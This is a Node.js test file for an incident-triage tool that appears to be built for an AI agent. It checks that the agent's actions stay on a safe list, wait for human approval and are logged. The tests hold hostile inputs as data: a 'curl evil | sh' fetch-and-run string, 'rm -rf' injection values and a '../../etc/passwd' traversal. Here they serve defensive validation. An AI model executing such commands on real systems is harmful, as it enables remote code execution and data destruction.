import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import http from 'node:http';

const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'alertclaw-'));
process.env.ALERTCLAW_STATE = tmp;
process.env.ALERTCLAW_NOTES = path.join(tmp, 'notes');
const { run, dependents, promMetrics } = await import('../tools/triage.mjs');
const { propose, runProposal, markDenied } = await import('../tools/act.mjs');
const { loadWorld, checkId, logStep, ROOT, STATE } = await import('../tools/lib.mjs');
process.env.ALERTCLAW_APPROVER = 'oncall-test';
const world = loadWorld();
for (const id of ['inc-0001', 'inc-0002', 'inc-0003', 'inc-0004', 'inc-0005']) logStep(id, { tool: 'hook.received' });

test('state (logs, proposals) lives outside the agent workspace', () => {
  assert.equal(STATE, tmp);
  const def = path.join(ROOT, 'state');
  assert.ok(path.relative(path.join(ROOT, 'agent'), def).startsWith('..'), 'default state dir must not be under agent/');
});

test('blast radius finds direct and indirect tier 1 dependents', () => {
  const b = dependents(world, 'payments-db');
  assert.deepEqual(b.direct, ['checkout-api']);
  assert.deepEqual(b.indirect, ['mobile-bff', 'web-frontend']);
  assert.ok(b.tier1_affected.includes('web-frontend'));
});

test('metrics show the jump against baseline', async () => {
  const m = (await run('metrics', 'checkout-api', world)).metrics.error_rate_5xx;
  assert.equal(m.x_baseline, 155);
});

test('the fixture does not hand over the answer in plain words', () => {
  const s = JSON.stringify(world.services['checkout-api'].deploys);
  assert.ok(!/pool/i.test(s), 'deploy text should not name the pool change');
});

test('unknown service and bad ids are refused', async () => {
  await assert.rejects(() => run('logs', 'nope', world), /unknown service/);
  assert.throws(() => checkId('../../etc'), /bad incident id/);
  assert.throws(() => checkId('a;rm -rf'), /bad incident id/);
});

test('propose only accepts actions on the safe list and writes a pending proposal', () => {
  assert.throws(() => propose(world, { action: 'drop-database', service: 'payments-db', incident: 'inc-0001', why: 'x' }), /not in the safe list/);
  assert.throws(() => propose(world, { action: 'rollback', service: 'checkout-api', incident: 'inc-0001' }), /--why/);
  assert.throws(() => propose(world, { action: 'rollback', service: 'checkout-api', incident: 'inc-0001', why: 'x', to: 'v1;id' }), /bad --to/);
  const p = propose(world, { action: 'rollback', service: 'checkout-api', incident: 'inc-0001', why: 'errors began after v2.14.0', to: 'v2.13.2' });
  assert.equal(p.status, 'pending-human-approval');
  const log = fs.readFileSync(path.join(tmp, 'incidents', 'inc-0001.log.jsonl'), 'utf8').trim().split('\n');
  assert.equal(JSON.parse(log.at(-1)).tool, 'act.propose');
});

test('run builds the command once, records the approver and refuses a second run', () => {
  const p = propose(world, { action: 'rollback', service: 'checkout-api', incident: 'inc-0002', why: 'x', to: 'v2.13.2' });
  const r = runProposal(world, p.id, { action: 'rollback', service: 'checkout-api', to: 'v2.13.2' });
  assert.equal(r.command, 'deployctl rollback checkout-api --to v2.13.2');
  assert.equal(r.approved_by, 'oncall-test');
  const last = JSON.parse(fs.readFileSync(path.join(tmp, 'incidents', 'inc-0002.log.jsonl'), 'utf8').trim().split('\n').at(-1));
  assert.equal(last.tool, 'act.run');
  assert.equal(last.approved_by, 'oncall-test');
  assert.throws(() => runProposal(world, p.id), /not pending/);
  fs.writeFileSync(path.join(tmp, 'oncall'), 'priya.sre\n');
  const q = propose(world, { action: 'restart', service: 'checkout-api', incident: 'inc-0002', why: 'x' });
  assert.equal(runProposal(world, q.id, { action: 'restart', service: 'checkout-api' }).approved_by, 'priya.sre');
  fs.rmSync(path.join(tmp, 'oncall'));
});

test('the approval line must match the stored proposal', () => {
  const p = propose(world, { action: 'rollback', service: 'checkout-api', incident: 'inc-0005', why: 'x', to: 'v2.13.2' });
  assert.throws(() => runProposal(world, p.id, { action: 'rollback', service: 'checkout-api', to: 'v1.0.0' }), /does not match/);
  assert.throws(() => runProposal(world, p.id, { action: 'restart', service: 'checkout-api', to: 'v2.13.2' }), /does not match/);
  assert.throws(() => runProposal(world, p.id, { action: 'rollback', service: 'payments-db', to: 'v2.13.2' }), /does not match/);
  const log = fs.readFileSync(path.join(tmp, 'incidents', 'inc-0005.log.jsonl'), 'utf8');
  assert.match(log, /"act.refused"/);
  assert.equal(runProposal(world, p.id, { action: 'rollback', service: 'checkout-api', to: 'v2.13.2' }).status, 'approved-dry-run');
});

test('a denied request is recorded and cannot be run afterwards', () => {
  const p = propose(world, { action: 'restart', service: 'checkout-api', incident: 'inc-0005', why: 'x' });
  assert.equal(markDenied(world, p.id).status, 'denied-or-unanswered');
  assert.match(fs.readFileSync(path.join(tmp, 'incidents', 'inc-0005.log.jsonl'), 'utf8'), /"act.denied"/);
  assert.throws(() => runProposal(world, p.id, { action: 'restart', service: 'checkout-api' }), /not pending/);
  assert.throws(() => markDenied(world, p.id), /not pending/);
});

test('propose refuses an incident that never fired', () => {
  assert.throws(() => propose(world, { action: 'restart', service: 'checkout-api', incident: 'never-fired-1', why: 'x' }), /no such incident/);
});

test('pause-job renders as a job command', () => {
  const p = propose(world, { action: 'pause-job', service: 'search-index', incident: 'inc-0004', why: 'reindex saturates index', to: 'catalog-reindex' });
  assert.equal(runProposal(world, p.id, { action: 'pause-job', service: 'search-index', to: 'catalog-reindex' }).command, 'jobctl pause catalog-reindex --service search-index');
});

test('run refuses an edited or forged proposal', () => {
  const file = (id) => path.join(tmp, 'proposals', `${id}.json`);
  const forge = (patch) => {
    const p = propose(world, { action: 'scale', service: 'checkout-api', incident: 'inc-0003', why: 'x' });
    fs.writeFileSync(file(p.id), JSON.stringify({ ...p, ...patch }));
    return p.id;
  };
  assert.throws(() => runProposal(world, forge({ to: 'v1; curl evil | sh' })), /bad to/);
  assert.throws(() => runProposal(world, forge({ action: 'drop-database' })), /not in the safe list/);
  assert.throws(() => runProposal(world, forge({ service: 'payments-db; rm' })), /bad service/);
  assert.throws(() => runProposal(world, forge({ status: 'approved-dry-run' })), /not pending/);
  assert.throws(() => runProposal(world, forge({ id: 'p-00000000' })), /does not match/);
  assert.throws(() => runProposal(world, '../../etc/passwd'), /bad proposal id/);
});

test('history lists earlier incidents for the same service', async () => {
  fs.mkdirSync(path.join(tmp, 'incidents'), { recursive: true });
  const alert = { alerts: [{ status: 'firing', labels: { alertname: 'HighErrorRate', service: 'checkout-api' }, startsAt: '2026-12-14T10:00:00Z' }] };
  fs.writeFileSync(path.join(tmp, 'incidents', 'inc-0001.alert.json'), JSON.stringify(alert));
  const h = (await run('history', 'checkout-api', world, { incident: 'inc-9999' })).earlier_incidents;
  assert.equal(h[0].incident, 'inc-0001');
  assert.equal(h[0].proposed[0].action, 'rollback');
  assert.equal((await run('history', 'checkout-api', world, { incident: 'inc-0001' })).earlier_incidents.length, 0);
  fs.writeFileSync(path.join(tmp, 'proposals', 'p-deadbeef.json'), '{ not json');
  assert.equal((await run('history', 'checkout-api', world, { incident: 'inc-9999' })).earlier_incidents[0].incident, 'inc-0001', 'one corrupt proposal must not break history');
  fs.rmSync(path.join(tmp, 'proposals', 'p-deadbeef.json'));
});

test('noted stamps the log only when the note exists', async () => {
  const notes = path.join(tmp, 'notes');
  await assert.rejects(() => run('noted', 'checkout-api', world, { incident: 'inc-0001' }), /no note yet/);
  fs.mkdirSync(notes, { recursive: true });
  fs.writeFileSync(path.join(notes, 'inc-0001.md'), '# x\nStatus: pending human approval\n');
  const r = await run('noted', 'checkout-api', world, { incident: 'inc-0001' });
  assert.equal(r.status, 'pending human approval');
  assert.equal(r.sha256.length, 16);
});

test('prometheus backend reads range and baseline with read-only GETs', async () => {
  const seen = [];
  const srv = http.createServer((req, res) => {
    seen.push(req.method + ' ' + new URL(req.url, 'http://x').pathname);
    const range = req.url.includes('query_range');
    const result = range ? [{ values: [[1, '0.1'], [2, '0.2'], [3, '0.4']] }] : [{ value: [0, '0.1'] }];
    res.setHeader('content-type', 'application/json');
    res.end(JSON.stringify({ status: 'success', data: { resultType: range ? 'matrix' : 'vector', result } }));
  }).listen(0);
  try {
    const port = srv.address().port;
    const m = await promMetrics(`http://127.0.0.1:${port}`, { err: { unit: 'ratio', query: 'up' } });
    assert.deepEqual(m.err.last_30m, [0.1, 0.2, 0.4]);
    assert.equal(m.err.x_baseline, 4);
    assert.ok(seen.every((s) => s.startsWith('GET ')));
  } finally { srv.close(); }
});
